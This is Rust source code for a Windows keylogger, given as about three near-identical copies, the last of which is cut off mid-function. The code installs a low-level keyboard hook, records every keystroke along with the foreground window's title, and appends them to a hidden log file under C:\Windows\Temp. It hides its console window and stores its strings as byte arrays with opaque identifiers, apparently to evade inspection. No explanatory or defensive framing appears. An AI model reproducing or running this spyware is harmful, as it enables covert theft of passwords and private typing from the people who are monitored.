#![windows_subsystem = "windows"]

use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, 
    HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, 
    VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, 
    VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, 
    VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN,
    VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN,
    WM_KEYUP, WM_SYSKEYDOWN
};

static mut v1: bool = false;
static mut v2: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut v3: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn a0(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    let mut v_empty = vec
![];
    let _ = v_empty;
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        let c1 = (WM_KEYDOWN as usize, WM_SYSKEYDOWN as usize);
        if w_param == c1.0 || w_param == c1.1 {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let current_window = GetForegroundWindow();
            if current_window != v2 {
                v2 = current_window;
                let mut window_title = vec![0u16; 256];
                GetWindowTextW(current_window, window_title.as_mut_ptr(), 256);
                let title = String::from_utf16_lossy(&window_title);
                let s1: Vec<u8> = vec![10, 10, 91, 87, 105, 110, 100, 111, 119, 58, 32, 93, 10];
                let s2: &str = &s1.iter().map(|&x| x as char).collect::<String>();
                a1(&format!("{}{}{}", s2, title.trim_end_matches('\0'), s2));
            }

            let k = p.vkCode as i32;
            let key = match k {
                0x41 => if (caps ^ v1) { "A" } else { "a" },
                0x42 => if (caps ^ v1) { "B" } else { "b" },
                0x43 => if (caps ^ v1) { "C" } else { "c" },
                0x44 => if (caps ^ v1) { "D" } else { "d" },
                0x45 => if (caps ^ v1) { "E" } else { "e" },
                0x46 => if (caps ^ v1) { "F" } else { "f" },
                0x47 => if (caps ^ v1) { "G" } else { "g" },
                0x48 => if (caps ^ v1) { "H" } else { "h" },
                0x49 => if (caps ^ v1) { "I" } else { "i" },
                0x4A => if (caps ^ v1) { "J" } else { "j" },
                0x4B => if (caps ^ v1) { "K" } else { "k" },
                0x4C => if (caps ^ v1) { "L" } else { "l" },
                0x4D => if (caps ^ v1) { "M" } else { "m" },
                0x4E => if (caps ^ v1) { "N" } else { "n" },
                0x4F => if (caps ^ v1) { "O" } else { "o" },
                0x50 => if (caps ^ v1) { "P" } else { "p" },
                0x51 => if (caps ^ v1) { "Q" } else { "q" },
                0x52 => if (caps ^ v1) { "R" } else { "r" },
                0x53 => if (caps ^ v1) { "S" } else { "s" },
                0x54 => if (caps ^ v1) { "T" } else { "t" },
                0x55 => if (caps ^ v1) { "U" } else { "u" },
                0x56 => if (caps ^ v1) { "V" } else { "v" },
                0x57 => if (caps ^ v1) { "W" } else { "w" },
                0x58 => if (caps ^ v1) { "X" } else { "x" },
                0x59 => if (caps ^ v1) { "Y" } else { "y" },
                0x5A => if (caps ^ v1) { "Z" } else { "z" },
                VK_SLEEP => b2(&[91, 83, 76, 69, 69, 80, 93]),
                VK_NUMPAD0 => "0", VK_NUMPAD1 => "1", VK_NUMPAD2 => "2", VK_NUMPAD3 => "3",
                VK_NUMPAD4 => "4", VK_NUMPAD5 => "5", VK_NUMPAD6 => "6", VK_NUMPAD7 => "7",
                VK_NUMPAD8 => "8", VK_NUMPAD9 => "9", VK_MULTIPLY => "*", VK_ADD => "+",
                VK_SEPARATOR => "-", VK_SUBTRACT => "-", VK_DECIMAL => ".", VK_DIVIDE => "/",
                0x70 => b2(&[91, 70, 49, 93]), 0x71 => b2(&[91, 70, 50, 93]), 0x72 => b2(&[91, 70, 51, 93]),
                0x73 => b2(&[91, 70, 52, 93]), 0x74 => b2(&[91, 70, 53, 93]), 0x75 => b2(&[91, 70, 54, 93]),
                0x76 => b2(&[91, 70, 55, 93]), 0x77 => b2(&[91, 70, 56, 93]), 0x78 => b2(&[91, 70, 57, 93]),
                0x79 => b2(&[91, 70, 49, 48, 93]), 0x7A => b2(&[91, 70, 49, 49, 93]), 0x7B => b2(&[91, 70, 49, 50, 93]),
                0x7C => b2(&[91, 70, 49, 51, 93]), 0x7D => b2(&[91, 70, 49, 52, 93]), 0x7E => b2(&[91, 70, 49, 53, 93]),
                0x7F => b2(&[91, 70, 49, 54, 93]), 0x80 => b2(&[91, 70, 49, 55, 93]), 0x81 => b2(&[91, 70, 49, 56, 93]),
                0x82 => b2(&[91, 70, 49, 57, 93]), 0x83 => b2(&[91, 70, 50, 48, 93]), 0x84 => b2(&[91, 70, 50, 49, 93]),
                0x85 => b2(&[91, 70, 50, 50, 93]), 0x86 => b2(&[91, 70, 50, 51, 93]), 0x87 => b2(&[91, 70, 50, 52, 93]),
                VK_NUMLOCK => b2(&[91, 78, 85, 77, 45, 76, 79, 67, 75, 93]), VK_SCROLL => b2(&[91, 83, 67, 82, 79, 76, 76, 45, 76, 79, 67, 75, 93]),
                VK_BACK => b2(&[91, 66, 65, 67, 75, 93]), VK_TAB => b2(&[91, 84, 65, 66, 93]), VK_CLEAR => b2(&[91, 67, 76, 69, 65, 82, 93]),
                VK_RETURN => b2(&[91, 69, 78, 84, 69, 82, 93]), VK_SHIFT => b2(&[91, 83, 72, 73, 70, 84, 93]),
                VK_CONTROL => b2(&[91, 67, 84, 82, 76, 93]), VK_MENU => b2(&[91, 65, 76, 84, 93]), VK_PAUSE => b2(&[91, 80, 65, 85, 83, 69, 93]),
                VK_CAPITAL => b2(&[91, 67, 65, 80, 45, 76, 79, 67, 75, 93]), VK_ESCAPE => b2(&[91, 69, 83, 67, 93]),
                VK_SPACE => b2(&[91, 83, 80, 65, 67, 69, 93]), VK_PRIOR => b2(&[91, 80, 65, 71, 69, 85, 80, 93]),
                VK_NEXT => b2(&[91, 80, 65, 71, 69, 68, 79, 87, 78, 93]), VK_END => b2(&[91, 69, 78, 68, 93]),
                VK_HOME => b2(&[91, 72, 79, 77, 69, 93]), VK_LEFT => b2(&[91, 76, 69, 70, 84, 93]),
                VK_UP => b2(&[91, 85, 80, 93]), VK_RIGHT => b2(&[91, 82, 73, 71, 72, 84, 93]),
                VK_DOWN => b2(&[91, 68, 79, 87, 78, 93]), VK_SELECT => b2(&[91, 83, 69, 76, 69, 67, 84, 93]),
                VK_PRINT => b2(&[91, 80, 82, 73, 78, 84, 93]), VK_SNAPSHOT => b2(&[91, 80, 82, 84, 83, 67, 82, 78, 93]),
                VK_INSERT => b2(&[91, 73, 78, 83, 93]), VK_DELETE => b2(&[91, 68, 69, 76, 93]),
                VK_HELP => b2(&[91, 72, 69, 76, 80, 93]), 0x30 => if v1 { "!" } else { "1" }, 0x31 => if v1 { "@" } else { "2" },
                0x32 => if v1 { "#" } else { "3" }, 0x33 => if v1 { "$" } else { "4" }, 0x34 => if v1 { "%" } else { "5" },
                0x35 => if v1 { "^" } else { "6" }, 0x36 => if v1 { "&" } else { "7" }, 0x37 => if v1 { "*" } else { "8" },
                0x38 => if v1 { "(" } else { "9" }, 0x39 => if v1 { ")" } else { "0" }, VK_LWIN => b2(&[91, 87, 73, 78, 93]),
                VK_RWIN => b2(&[91, 87, 73, 78, 93]), VK_LSHIFT => b2(&[91, 83, 72, 73, 70, 84, 93]),
                VK_RSHIFT => b2(&[91, 83, 72, 73, 70, 84, 93]), VK_LCONTROL => b2(&[91, 67, 84, 82, 76, 93]),
                VK_RCONTROL => b2(&[91, 67, 84, 82, 76, 93]), VK_OEM_1 => if v1 { ":" } else { ";" },
                VK_OEM_PLUS => if v1 { "+" } else { "=" }, VK_OEM_COMMA => if v1 { "<" } else { "," },
                VK_OEM_MINUS => if v1 { "_" } else { "-" }, VK_OEM_PERIOD => if v1 { ">" } else { "." },
                VK_OEM_2 => if v1 { "?" } else { "/" }, VK_OEM_3 => if v1 { "~" } else { "`" },
                VK_OEM_4 => if v1 { "{" } else { "[" }, VK_OEM_5 => if v1 { "\\" } else { "|" },
                VK_OEM_6 => if v1 { "}" } else { "]" }, VK_OEM_7 => if v1 { "\"" } else { "'" },
                VK_PLAY => b2(&[91, 80, 76, 65, 89, 93]), VK_ZOOM => b2(&[91, 90, 79, 79, 77, 93]),
                VK_OEM_CLEAR => b2(&[91, 67, 76, 69, 65, 82, 93]), VK_CANCEL => b2(&[91, 67, 84, 82, 76, 45, 67, 93]),
                _ => b2(&[91, 85, 78, 75, 78, 79, 87, 78, 93]),
            };

            if k >= VK_LSHIFT as i32 && k <= VK_RSHIFT as i32 {
                v1 = true;
            } else if k == VK_SHIFT as i32 {
                v1 = true;
            }

            a1(key);
        }

        if w_param == WM_KEYUP as usize && (p.vkCode == VK_LSHIFT as u32 || p.vkCode == VK_RSHIFT as u32) {
            v1 = false;
        }
    }

    CallNextHookEx(v3, n_code, w_param, l_param)
}

fn a1(content: &str) {
    let p: Vec<u8> = vec![67, 58, 92, 87, 105, 110, 100, 111, 119, 115, 92, 84, 101, 109, 112, 92, 108, 111, 103, 46, 116, 120, 116];
    let path = p.iter().map(|&x| x as char).collect::<String>();
    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open(path) {
        let _ = writeln!(f, "{}", content);
    }
}

unsafe fn a2() {
    UnhookWindowsHookEx(v3);
}

fn b2(arr: &[u8]) -> &'static str {
    let s: String = arr.iter().map(|&x| x as char).collect();
    Box::leak(s.into_boxed_str())
}

fn main(){
    unsafe{
        let s_start: Vec<u8> = vec![42, 91, 42, 93, 32, 76, 111, 103, 103, 101, 114, 32, 115, 116, 97, 114, 116, 101, 100];
        println!("{}", s_start.iter().map(|&x| x as char).collect::<String>());

        let h_instance = GetModuleHandleW(null_mut());

        if h_instance.is_null() {
            let s_fail: Vec<u8> = vec![70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 103, 101, 116, 32, 109, 111, 100, 117, 108, 101, 32, 104, 97, 110, 100, 108, 101];
            println!("{}", s_fail.iter().map(|&x| x as char).collect::<String>());
            return;
        }

        v3 = winapi::um::winuser::SetWindowsHookExW(
            winapi::um::winuser::WH_KEYBOARD_LL,
            Some(a0),
            h_instance,
            0,
        );

        if v3.is_null() {
            let s_hook_fail: Vec<u8> = vec![70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 115, 101, 116, 32, 104, 111, 111, 107];
            println!("{}", s_hook_fail.iter().map(|&x| x as char).collect::<String>());
            return;
        }

        let s_capture: Vec<u8> = vec![42, 91, 42, 93, 32, 75, 101, 121, 67, 97, 112, 116, 117, 114, 101, 32, 115, 116, 97, 114, 116, 101, 100, 32, 104, 97, 110, 100, 108, 101, 114, 32, 115, 101, 116];
        println!("{}", s_capture.iter().map(|&x| x as char).collect::<String>());

        let mut msg = std::mem::zeroed();
        while GetMessageW(&mut msg, null_mut(), 0, 0) > 0{
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }

        a2();
    }
}#![windows_subsystem = "windows"]

use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, 
    HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, 
    VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, 
    VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, 
    VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN,
    VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN,
    WM_KEYUP, WM_SYSKEYDOWN, SetWindowsHookExW, WH_KEYBOARD_LL, MSG
};

static mut v1: bool = false;
static mut v2: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut v3: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn a0(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    let mut v_empty = vec![];
    let _ = v_empty;
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        let c1 = (WM_KEYDOWN as usize, WM_SYSKEYDOWN as usize);
        if w_param == c1.0 || w_param == c1.1 {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let current_window = GetForegroundWindow();
            if current_window != v2 {
                v2 = current_window;
                let mut window_title = vec![0u16; 256];
                GetWindowTextW(current_window, window_title.as_mut_ptr(), 256);
                let title = String::from_utf16_lossy(&window_title);
                let s1: Vec<u8> = vec![10, 10, 91, 87, 105, 110, 100, 111, 119, 58, 32, 93, 10];
                let s2: &str = &s1.iter().map(|&x| x as char).collect::<String>();
                a1(&format!("{}{}{}", s2, title.trim_end_matches('\0'), s2));
            }

            let k = p.vkCode as i32;
            let key = match k {
                0x41 => if (caps ^ v1) { "A" } else { "a" },
                0x42 => if (caps ^ v1) { "B" } else { "b" },
                0x43 => if (caps ^ v1) { "C" } else { "c" },
                0x44 => if (caps ^ v1) { "D" } else { "d" },
                0x45 => if (caps ^ v1) { "E" } else { "e" },
                0x46 => if (caps ^ v1) { "F" } else { "f" },
                0x47 => if (caps ^ v1) { "G" } else { "g" },
                0x48 => if (caps ^ v1) { "H" } else { "h" },
                0x49 => if (caps ^ v1) { "I" } else { "i" },
                0x4A => if (caps ^ v1) { "J" } else { "j" },
                0x4B => if (caps ^ v1) { "K" } else { "k" },
                0x4C => if (caps ^ v1) { "L" } else { "l" },
                0x4D => if (caps ^ v1) { "M" } else { "m" },
                0x4E => if (caps ^ v1) { "N" } else { "n" },
                0x4F => if (caps ^ v1) { "O" } else { "o" },
                0x50 => if (caps ^ v1) { "P" } else { "p" },
                0x51 => if (caps ^ v1) { "Q" } else { "q" },
                0x52 => if (caps ^ v1) { "R" } else { "r" },
                0x53 => if (caps ^ v1) { "S" } else { "s" },
                0x54 => if (caps ^ v1) { "T" } else { "t" },
                0x55 => if (caps ^ v1) { "U" } else { "u" },
                0x56 => if (caps ^ v1) { "V" } else { "v" },
                0x57 => if (caps ^ v1) { "W" } else { "w" },
                0x58 => if (caps ^ v1) { "X" } else { "x" },
                0x59 => if (caps ^ v1) { "Y" } else { "y" },
                0x5A => if (caps ^ v1) { "Z" } else { "z" },
                VK_SLEEP => b2(&[91, 83, 76, 69, 69, 80, 93]),
                VK_NUMPAD0 => "0", VK_NUMPAD1 => "1", VK_NUMPAD2 => "2", VK_NUMPAD3 => "3",
                VK_NUMPAD4 => "4", VK_NUMPAD5 => "5", VK_NUMPAD6 => "6", VK_NUMPAD7 => "7",
                VK_NUMPAD8 => "8", VK_NUMPAD9 => "9", VK_MULTIPLY => "*", VK_ADD => "+",
                VK_SEPARATOR => "-", VK_SUBTRACT => "-", VK_DECIMAL => ".", VK_DIVIDE => "/",
                0x70 => b2(&[91, 70, 49, 93]), 0x71 => b2(&[91, 70, 50, 93]), 0x72 => b2(&[91, 70, 51, 93]),
                0x73 => b2(&[91, 70, 52, 93]), 0x74 => b2(&[91, 70, 53, 93]), 0x75 => b2(&[91, 70, 54, 93]),
                0x76 => b2(&[91, 70, 55, 93]), 0x77 => b2(&[91, 70, 56, 93]), 0x78 => b2(&[91, 70, 57, 93]),
                0x79 => b2(&[91, 70, 49, 48, 93]), 0x7A => b2(&[91, 70, 49, 49, 93]), 0x7B => b2(&[91, 70, 49, 50, 93]),
                0x7C => b2(&[91, 70, 49, 51, 93]), 0x7D => b2(&[91, 70, 49, 52, 93]), 0x7E => b2(&[91, 70, 49, 53, 93]),
                0x7F => b2(&[91, 70, 49, 54, 93]), 0x80 => b2(&[91, 70, 49, 55, 93]), 0x81 => b2(&[91, 70, 49, 56, 93]),
                0x82 => b2(&[91, 70, 49, 57, 93]), 0x83 => b2(&[91, 70, 50, 48, 93]), 0x84 => b2(&[91, 70, 50, 49, 93]),
                0x85 => b2(&[91, 70, 50, 50, 93]), 0x86 => b2(&[91, 70, 50, 51, 93]), 0x87 => b2(&[91, 70, 50, 52, 93]),
                VK_NUMLOCK => b2(&[91, 78, 85, 77, 45, 76, 79, 67, 75, 93]), VK_SCROLL => b2(&[91, 83, 67, 82, 79, 76, 76, 45, 76, 79, 67, 75, 93]),
                VK_BACK => b2(&[91, 66, 65, 67, 75, 93]), VK_TAB => b2(&[91, 84, 65, 66, 93]), VK_CLEAR => b2(&[91, 67, 76, 69, 65, 82, 93]),
                VK_RETURN => b2(&[91, 69, 78, 84, 69, 82, 93]), VK_SHIFT => b2(&[91, 83, 72, 73, 70, 84, 93]),
                VK_CONTROL => b2(&[91, 67, 84, 82, 76, 93]), VK_MENU => b2(&[91, 65, 76, 84, 93]), VK_PAUSE => b2(&[91, 80, 65, 85, 83, 69, 93]),
                VK_CAPITAL => b2(&[91, 67, 65, 80, 45, 76, 79, 67, 75, 93]), VK_ESCAPE => b2(&[91, 69, 83, 67, 93]),
                VK_SPACE => b2(&[91, 83, 80, 65, 67, 69, 93]), VK_PRIOR => b2(&[91, 80, 65, 71, 69, 85, 80, 93]),
                VK_NEXT => b2(&[91, 80, 65, 71, 69, 68, 79, 87, 78, 93]), VK_END => b2(&[91, 69, 78, 68, 93]),
                VK_HOME => b2(&[91, 72, 79, 77, 69, 93]), VK_LEFT => b2(&[91, 76, 69, 70, 84, 93]),
                VK_UP => b2(&[91, 85, 80, 93]), VK_RIGHT => b2(&[91, 82, 73, 71, 72, 84, 93]),
                VK_DOWN => b2(&[91, 68, 79, 87, 78, 93]), VK_SELECT => b2(&[91, 83, 69, 76, 69, 67, 84, 93]),
                VK_PRINT => b2(&[91, 80, 82, 73, 78, 84, 93]), VK_SNAPSHOT => b2(&[91, 80, 82, 84, 83, 67, 82, 78, 93]),
                VK_INSERT => b2(&[91, 73, 78, 83, 93]), VK_DELETE => b2(&[91, 68, 69, 76, 93]),
                VK_HELP => b2(&[91, 72, 69, 76, 80, 93]), 0x30 => if v1 { "!" } else { "1" }, 0x31 => if v1 { "@" } else { "2" },
                0x32 => if v1 { "#" } else { "3" }, 0x33 => if v1 { "$" } else { "4" }, 0x34 => if v1 { "%" } else { "5" },
                0x35 => if v1 { "^" } else { "6" }, 0x36 => if v1 { "&" } else { "7" }, 0x37 => if v1 { "*" } else { "8" },
                0x38 => if v1 { "(" } else { "9" }, 0x39 => if v1 { ")" } else { "0" }, VK_LWIN => b2(&[91, 87, 73, 78, 93]),
                VK_RWIN => b2(&[91, 87, 73, 78, 93]), VK_LSHIFT => b2(&[91, 83, 72, 73, 70, 84, 93]),
                VK_RSHIFT => b2(&[91, 83, 72, 73, 70, 84, 93]), VK_LCONTROL => b2(&[91, 67, 84, 82, 76, 93]),
                VK_RCONTROL => b2(&[91, 67, 84, 82, 76, 93]), VK_OEM_1 => if v1 { ":" } else { ";" },
                VK_OEM_PLUS => if v1 { "+" } else { "=" }, VK_OEM_COMMA => if v1 { "<" } else { "," },
                VK_OEM_MINUS => if v1 { "_" } else { "-" }, VK_OEM_PERIOD => if v1 { ">" } else { "." },
                VK_OEM_2 => if v1 { "?" } else { "/" }, VK_OEM_3 => if v1 { "~" } else { "`" },
                VK_OEM_4 => if v1 { "{" } else { "[" }, VK_OEM_5 => if v1 { "\\" } else { "|" },
                VK_OEM_6 => if v1 { "}" } else { "]" }, VK_OEM_7 => if v1 { "\"" } else { "'" },
                VK_PLAY => b2(&[91, 80, 76, 65, 89, 93]), VK_ZOOM => b2(&[91, 90, 79, 79, 77, 93]),
                VK_OEM_CLEAR => b2(&[91, 67, 76, 69, 65, 82, 93]), VK_CANCEL => b2(&[91, 67, 84, 82, 76, 45, 67, 93]),
                _ => b2(&[91, 85, 78, 75, 78, 79, 87, 78, 93]),
            };

            if k >= VK_LSHIFT as i32 && k <= VK_RSHIFT as i32 {
                v1 = true;
            } else if k == VK_SHIFT as i32 {
                v1 = true;
            }

            a1(key);
        }

        if w_param == WM_KEYUP as usize && (p.vkCode == VK_LSHIFT as u32 || p.vkCode == VK_RSHIFT as u32) {
            v1 = false;
        }
    }

    CallNextHookEx(v3, n_code, w_param, l_param)
}

fn a1(content: &str) {
    let p: Vec<u8> = vec![67, 58, 92, 87, 105, 110, 100, 111, 119, 115, 92, 84, 101, 109, 112, 92, 108, 111, 103, 46, 116, 120, 116];
    let path = p.iter().map(|&x| x as char).collect::<String>();
    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open(path) {
        let _ = writeln!(f, "{}", content);
    }
}

unsafe fn a2() {
    UnhookWindowsHookEx(v3);
}

fn b2(arr: &[u8]) -> &'static str {
    let s: String = arr.iter().map(|&x| x as char).collect();
    Box::leak(s.into_boxed_str())
}

fn main(){
    unsafe{
        let s_start: Vec<u8> = vec![42, 91, 42, 93, 32, 76, 111, 103, 103, 101, 114, 32, 115, 116, 97, 114, 116, 101, 100];
        println!("{}", s_start.iter().map(|&x| x as char).collect::<String>());

        let h_instance = GetModuleHandleW(null_mut());

        if h_instance.is_null() {
            let s_fail: Vec<u8> = vec![70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 103, 101, 116, 32, 109, 111, 100, 117, 108, 101, 32, 104, 97, 110, 100, 108, 101];
            println!("{}", s_fail.iter().map(|&x| x as char).collect::<String>());
            return;
        }

        v3 = SetWindowsHookExW(
            WH_KEYBOARD_LL,
            Some(a0),
            h_instance,
            0,
        );

        if v3.is_null() {
            let s_hook_fail: Vec<u8> = vec![70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 115, 101, 116, 32, 104, 111, 111, 107];
            println!("{}", s_hook_fail.iter().map(|&x| x as char).collect::<String>());
            return;
        }

        let s_capture: Vec<u8> = vec![42, 91, 42, 93, 32, 75, 101, 121, 67, 97, 112, 116, 117, 114, 101, 32, 115, 116, 97, 114, 116, 101, 100, 32, 104, 97, 110, 100, 108, 101, 114, 32, 115, 101, 116];
        println!("{}", s_capture.iter().map(|&x| x as char).collect::<String>());

        let mut msg: MSG = std::mem::zeroed();
        while GetMessageW(&mut msg, null_mut(), 0, 0) > 0{
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }

        a2();
    }
}

#![windows_subsystem = "windows"]

use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, 
    HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, 
    VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, 
    VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, 
    VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN,
    VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN,
    WM_KEYUP, WM_SYSKEYDOWN, SetWindowsHookExW, WH_KEYBOARD_LL, MSG
};

static mut v1: bool = false;
static mut v2: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut v3: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn a0(n_code: i32, w_param: WPARAM, l_param: LPARAM) -> LRESULT {
    let mut v_empty = vec![];
    let _ = v_empty;
    if n_code == HC_ACTION {
        let p = &*(l_param as *const KBDLLHOOKSTRUCT);
        let c1 = (WM_KEYDOWN as usize, WM_SYSKEYDOWN as usize);
        if w_param == c1.0 || w_param == c1.1 {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let current_window = GetForegroundWindow();
            if current_window != v2 {
                v2 = current_window;
                let mut window_title = vec![0u16; 256];
                GetWindowTextW(current_window, window_title.as_mut_ptr(), 256);
                let title = String::from_utf16_lossy(&window_title);
                let s1: Vec<u8> = vec![10, 10, 91, 87, 105, 110, 100, 111, 119, 58, 32, 93, 10];
                let s2: &str = &s1.iter().map(|&x| x as char).collect::<String>();
                a1(&format!("{}{}{}", s2, title.trim_end_matches('\0'), s2));
            }

            let k = p.vkCode as i32;
            let key = match k {
                0x41 => if (caps ^ v1) { "A" } else { "a" },
                0x42 => if (caps ^ v1) { "B" } else { "b" },
                0x43 => if (caps ^ v1) { "C" } else { "c" },
                0x44 => if (caps ^ v1) { "D" } else { "d" },
                0x45 => if (caps ^ v1) { "E" } else { "e" },
                0x46 => if (caps ^ v1) { "F" } else { "f" },
                0x47 => if (caps ^ v1) { "G" } else { "g" },
                0x48 => if (caps ^ v1) { "H" } else { "h" },
                0x49 => if (caps ^ v1) { "I" } else { "i" },
                0x4A => if (caps ^ v1) { "J" } else { "j" },
                0x4B => if (caps ^ v1) { "K" } else { "k" },
                0x4C => if (caps ^ v1) { "L" } else { "l" },
                0x4D => if (caps ^ v1) { "M" } else { "m" },
                0x4E => if (caps ^ v1) { "N" } else { "n" },
                0x4F => if (caps ^ v1) { "O" } else { "o" },
                0x50 => if (caps ^ v1) { "P" } else { "p" },
                0x51 => if (caps ^ v1) { "Q" } else { "q" },
                0x52 => if (caps ^ v1) { "R" } else { "r" },
                0x53 => if (caps ^ v1) { "S" } else { "s" },
                0x54 => if (caps ^ v1) { "T" } else { "t" },
                0x55 => if (caps ^ v1) { "U" } else { "u" },
                0x56 => if (caps ^ v1) { "V" } else { "v" },
                0x57 => if (caps ^ v1) { "W" } else { "w" },
                0x58 => if (caps ^ v1) { "X" } else { "x" },
                0x59 => if (caps ^ v1) { "Y" } else { "y" },
                0x5A => if (caps ^ v1) { "Z" } else { "z" },
                VK_SLEEP => b2(&[91, 83, 76, 69, 69, 80, 93]),
                VK_NUMPAD0 => "0", VK_NUMPAD1 => "1", VK_NUMPAD2 => "2", VK_NUMPAD3 => "3",
                VK_NUMPAD4 => "4", VK_NUMPAD5 => "5", VK_NUMPAD6 => "6", VK_NUMPAD7 => "7",
                VK_NUMPAD8 => "8", VK_NUMPAD9 => "9", VK_MULTIPLY => "*", VK_ADD => "+",
                VK_SEPARATOR => "-", VK_SUBTRACT => "-", VK_DECIMAL => ".", VK_DIVIDE => "/",
                0x70 => b2(&[91, 70, 49, 93]), 0x71 => b2(&[91, 70, 50, 93]), 0x72 => b2(&[91, 70, 51, 93]),
                0x73 => b2(&[91, 70, 52, 93]), 0x74 => b2(&[91, 70, 53, 93]), 0x75 => b2(&[91, 70, 54, 93]),
                0x76 => b2(&[91, 70, 55, 93]), 0x77 => b2(&[91, 70, 56, 93]), 0x78 => b2(&[91, 70, 57, 93]),
